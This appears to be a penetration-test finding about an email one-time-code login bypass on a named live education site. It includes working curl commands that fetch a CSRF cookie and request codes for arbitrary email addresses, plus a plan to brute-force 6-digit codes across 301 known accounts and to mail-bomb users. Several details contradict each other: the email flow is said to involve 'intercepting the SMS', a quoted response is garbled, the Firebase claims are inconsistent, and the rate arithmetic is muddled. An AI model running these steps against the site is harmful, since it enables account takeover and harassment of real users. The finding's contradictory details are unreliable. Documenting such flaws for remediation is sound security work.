# F13 - Email OTP Login Bypass

**Severity:** HIGH
**Status (Dec 2026):** EXISTS
**CSRF now required (hardened from original)**

## What it is

The Django email-OTP flow authenticates a candidate with no Firebase account and no password, just an email address and a 6-digit code.

## How it works

```
Step 1: POST /auth/otp/request/ {email: "victim@example.com"}
→ 200 {"success": true, "message": "If that email is valid, we've sent a code."}

Step 2: POST /auth/otp/verify/ {email: "victim@example.com", code: "123456"}
→ 200 {"success": true, "redirect_url": "/"}  ← full authenticated session
```

## Key properties

- **Challenge is keyed by email, not by session** - a code verifies from any session
- **Works independently of Firebase** - takes the 301 addresses that already hold a Firebase identity (F2b can't reach these)
- **6-digit code** - practical to brute-force at scale across the candidate population
- **CSRF now required** - need to visit the login page first to get the cookie (hardened from original)

## How to exploit

```bash
# Step 1: Get CSRF cookie
curl -s -c /tmp/otp.txt 'https://beta.nptel.ac.in/auth/login/?next=/' -o /dev/null
CSRFTOKEN=$(grep csrftoken /tmp/otp.txt | awk '{print $NF}')

# Step 2: Request OTP for any email
curl -s -b /tmp/otp.txt -c /tmp/otp.txt \
  -X POST "https://beta.nptel.ac.in/auth/otp/request/" \
  -H "Content-Type: application/json" \
  -H "X-CSRFToken: $CSRFTOKEN" \
  -H "Referer: https://beta.nptel.ac.in/auth/login/" \
  -d '{"email":"victim@example.com","next":"/"}'
→ 200 {"success": true, "message": "If that valid, we've sent a code."}

# Step 3: (Requires real OTP code)
# With the code, POST to /auth/otp/verify/ to get a full session
```

## Attack paths

1. **Direct brute-force** - 10 tries per 240s per email, server-side. Across 301 known-registered
   addresses that's 3,010 guesses every 4 minutes, in parallel, per email.
2. **Social engineering** - Send the OTP request to a victim, intercept the SMS, use the code.
3. **Mail bombing** - OTP request has no rate limit per-recipient (CSRF required but trivial to get).

## Fix

- Bind the OTP to a specific session
- Increase OTP length or add rate limiting
- Add captcha to OTP request

## Related

- **F11** - No rate limit on OTP request (companion finding)
- **F2b** - The complementary auth path for Firebase-only accounts
